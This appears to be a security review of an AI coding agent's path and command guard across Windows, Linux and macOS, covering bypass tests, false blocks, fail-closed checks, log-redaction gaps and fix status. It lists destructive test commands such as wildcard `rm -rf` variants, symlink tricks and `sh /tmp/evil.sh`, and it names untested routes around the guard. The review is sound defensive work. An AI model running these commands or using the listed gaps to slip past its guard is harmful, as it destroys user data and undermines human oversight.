| 11 | Low | POSIX `_path_args` skips any wildcard token whose literal prefix is `/` or `~`; combined with fix 1, add a unit test that `rm -rf /var/l?g`, `rm -rf /et*/`, `rm -rf ~/*` (relative) and `cd /?; ...` cannot pass. |

Not in scope for a code change, but worth knowing: Windows `DEF-ROOT` blocks listing a
drive root and `SHP-DEL-REC`/`SHP-DEL-WILD` block every recursive/wildcard delete even in
a scratch folder (see false blocks). These are policy choices, not bypasses.

## False-block notes (not changed)

### Windows
- `DEF-ROOT`: `Get-ChildItem C:\` (listing a root folder) is blocked by rule design
  ("cannot be ... listed").
- `DEF-PROFILE` protects all of `C:\Users\Public` and `C:\Users\Default`; any scratch or
  project folder under `C:\Users\Public` is refused for read, write and copy (observed
  for `C:\Users\Public\scratch\...`).
- `SHP-DEL-REC` blocks every recursive delete anywhere: `Remove-Item -Recurse -Force
  C:\Users\Alice\proj\build` is blocked even in a project. `SHP-DEL-WILD` blocks every
  wildcard delete: `del C:\Users\Alice\proj\*.tmp` is blocked. Normal cleanup work in a
  project cannot pass without confirmation.
- Path rules have no read/write distinction: listing Program Files or reading a file in
  `AppData`, `Documents` or `ProgramData` is refused. This is the intended protection
  level, but it also blocks harmless read-only inspection.
- `DEF-PROGFILES` also covers the x86 defaults and `Program Files (x86)` on every fixed
  drive; any installer or app data there is unreadable to the agent.

### Linux
- `L-50` is `WARN` for all of `/home/**`, `~/**` and the standard user folders. Any
  ordinary read or write in a home project (`/home/alice/proj/main.py`) asks for
  confirmation, so day-to-day Coding work in a home folder always stops for "yes".
- `SHR-03` (`chmod -R`, `chown -R`) blocks recursive permission changes even inside a
  user project: `chmod -R 755 /home/alice/proj` is blocked.
- `SHR-07` matches the single token `truncate`: `truncate -s 0` on a project log is
  blocked.
- `SHR-02` includes `xargs rm`, which blocks any `xargs rm` in a scratch directory even
  when the input list only names project files.
- `L-46` match `crontab -` uses `-` to mean "any option", so `crontab -l` (read-only
  list) is blocked.
- `L-27` blocks the bare `mount` command (listing mounts), `L-47` blocks `modprobe`
  without arguments, `L-64` blocks bare `hostname` (read), `L-08` blocks reads under
  `/usr/share` (documentation, zoneinfo, dictionaries), `SHR-11` blocks `chattr -l`
  (reading attributes) and `SHR-01` matches a bare `format` token.
- `L-19` `/proc/**` and `L-05` `/sys/**` are BLOCK-ALL even for read-only inspection;
  `ls /proc` is refused, which may surprise users.

### macOS
- `M-19` `/Users/**` is BLOCK-ALL and dominates the `WARN` home rules `M-20` and `M-21`.
  The current user's own home (including projects, caches, `~/Library/Caches`) is
  blocked outright; normal work in `/Users/alice/proj` is refused.
- `M-19` also blocks `/Users/Shared`, so `M-22` (WARN) never applies.
- `M-05` blocks `/tmp`, `/var/tmp` and `/private/tmp` completely: even placing or
  running a temporary script there is refused.
- `M-07` blocks all of `/Library/**` for reading and writing.
- `M-42` `/usr/local/**` blocks any read/write/run under `/usr/local`, including an
  Intel Homebrew install and local admin tools; `M-01` blocks reads under `/usr/share`.
- `M-03` blocks all of `/System/Volumes/**`, including `/System/Volumes/Data/Users/...`
  paths that are ordinary user data on the data volume.
- `M-08` `/Applications/**` is only `WARN`, which is reasonable, but any command that
  merely lists `/Applications` asks for confirmation.

## Fail-closed and owner-file checks

| Check | Result |
| --- | --- |
| Missing Windows defaults file | `DEF-APP` for `check_path` and `check_command`; message names the error. PASS |
| Unreadable/malformed Windows defaults JSON (`{not json`) | `DEF-APP`. PASS |
| Missing Linux defaults file | `DEF-APP`. PASS |
| Missing macOS defaults file | `DEF-APP`. PASS |
| Malformed Linux/macOS defaults JSON | `DEF-APP`. PASS |
| Unknown OS name (`detect_guard_os("plan9")`) | Returns `unsupported`; loads the shared strict rules and fails closed with `DEF-APP` on unresolved paths and commands. PASS (fixed in 110f) |
| Owner `allow`/`exceptions` keys (Windows) | Ignored with reported error; `C:\Windows\System32` still blocked `DEF-SYS32`. PASS |
| Owner `allow`/`exceptions` keys (Linux) | Ignored with error; `/etc/shadow` still blocked `L-16`. PASS |
| Owner path that tries to cover a default | Owner path only adds; default rule still wins for the same path. PASS |
| Owner malformed relative path (`etc/passwd`) and folder (`../x`) on Linux | Ignored with clear errors; defaults still active. PASS |
| Owner folder entry on Linux (`Custom`) | Blocks `/home/alice/Custom/f` with `OWNER-FOLDER-1`. PASS |
| Owner folder entry on Windows (`Custom`) | Path `C:\\Data\\Custom\\f.txt` is blocked `OWNER-FOLDER-1` (source owner). PASS (fixed in 110f) |
| Owner entry with unsupported key | Reported in `owner_errors`, defaults still apply. PASS |

## Settings card and refusal log

- **Settings card cannot disable or edit a default rule.** Both defaults files are in
  `SKIP_FILES` (`website_settings.py` L30). `catalog()` skips them, and `_split_id`
  (L804) rejects any id whose file is not in `_files()`, so a crafted
  `computer-scope-defaults.json::path_rules` save is refused with "unknown setting".
  The card exposes only read-only default rows and additive owner entries.
- **Owner values validated on save.** Drives must be `X:`; folders/pathPatterns reject
  `/ \ : * ? " < > |`; paths must be absolute or `%VAR%` on Windows; empty list items
  rejected. `allow`/`exceptions` are rejected by the guard loader even if written by
  hand. No setting can remove or weaken a default.
- **Refusal log is not exposed through the web API.** `/api/computer/scope` returns
  default rules, owner entries/errors and the active list; it does not return
  `do_not_touch_log` rows. There is no `/api/...log` route for the safety log. The log
  file itself is under `DEF-APP` (`APP_FILES` includes `self.log_path`) and was blocked
  on path check (`win log path check: BLOCK DEF-APP`).
- **Log rows can leak secrets.** `_redact` (`do_not_touch.py` L1950) redacts
  `password=`/`token=`/`secret=`/`passphrase=`, `--password x`, `Authorization:
  Bearer x`, `curl -u x` and `ConvertTo-SecureString x`, but leaves unredacted:
  `mysql -u root -pSecret123`, `curl https://user:pass123@example.com/x`,
  `set AWS_SECRET_ACCESS_KEY=AKIA12345`, `git clone https://ghp_abc123@github.com/x/y`.
  Any blocked command containing one of these stores the secret in plain text in the
  local log JSONL. See fix 8. The Settings card does not display log rows, so this is a
  local-log exposure rather than a web-card leak.

## Not tested

- **No real Linux or macOS host.** All POSIX runs passed `os_name` into the guard on a
  Windows host. That exercises tokenising, matching, precedence, aliases by string, and
  `/System/Volumes/Data` rewriting, but **not** the `os.name != "nt"` branch in
  `_path_candidates` (real `realpath`), not `_inode_hits` (hardlink/inode detection), not
  real `/bin`→`/usr/bin` symlink merging, not APFS case behaviour on a real volume, and
  not macOS Unicode normalisation. Symlink attempts that were blocked (`ln -s /etc ...`,
  `ln -s /System ...`) were blocked by the link path/argument, not by resolving the
  link; a pre-existing symlink to a protected target from a non-protected location is
  covered only by code review of the realpath branch, not executed.
- **Real Windows filesystem edge cases:** 8.3 short-name expansion, junction resolution
  through `realpath`, EFI system partitions and volume-GUID paths were not exercised on
  this PC beyond what the existing 32-check suite covers; `D:` drive behavior was
  checked only with injected `drives=["C:","D:"]`, not a real second disk.
- **No destructive command was actually executed.** All decisions came from the guard
  functions with logging off; no disk, service, registry or file was changed.
- **Settings page rendering and HTTP flow** were not clicked in a browser. The save-path
  restriction was checked by reading `website_settings.py` and the route wiring, not by a
  live POST to `/api/settings/save` against the running server.
- **macOS Unicode look-alike paths** (NFD/NFC forms, full-width slashes) were not
  exercised. Full-width `/` is a different byte sequence on Linux/APFS and does not
  combine with ASCII `/etc` on those filesystems, but this was not run.
- **Unicode/homoglyph characters in commands** (for example Cyrillic letters in `rm`)
  were not tested; exec names must match exact bytes on the real filesystem, so a
  homoglyph command would normally fail at exec, but this is unverified.
- **Windows `Start-Process` / `Invoke-Expression` deeper combining**, PowerShell script
  blocks, `wmic` process creation and other LOLBins were only spot-checked; the
  `ScriptBlock`/encoded paths that are implemented failed closed in the tested forms.
- **Shebang and executable-bit scripts on POSIX** (`./evil.sh` without `sh`) were not
  tested; `sh /tmp/evil.sh` and `sh /tmp/x.sh` were, and both show the script-content
  gap (one ALLOW on Linux, one WARN).
- **Log rotation, concurrent log writes, and the FreeDive refusal-log path** were not
  exercised; only the Coding log path and `_redact` were checked.

## Pass 110e status

Pass 110e closed every critical and high FAIL in this review (33 of 34 FAIL rows: Windows 27, 40, 41, 42, 57, 58, 59, 60, 61, 62; Linux 3, 4, 5, 9, 11, 14, 18, 20, 33, 36, 71, 72, 82, 83, 86, 87; macOS 1, 2, 3, 4, 5, 43, 46). Each closed row is marked "fixed in 110e" above and covered by a regression check in `scripts/do_not_touch_test.py` (65/65 checks). Windows 67 (medium) and ordered fix items 7 to 10 remain open. See `GamePlan/110e-guard-critical-fixes.md`.

## Pass 110f status

Pass 110f closed the remaining open items in this review: Windows FAIL 67 and ordered fix items 7, 8, 9 and 10. Every FAIL row and every ordered fix item is now marked closed. The suite has 70/70 checks passing; see `GamePlan/110f-guard-remaining-fixes.md`.
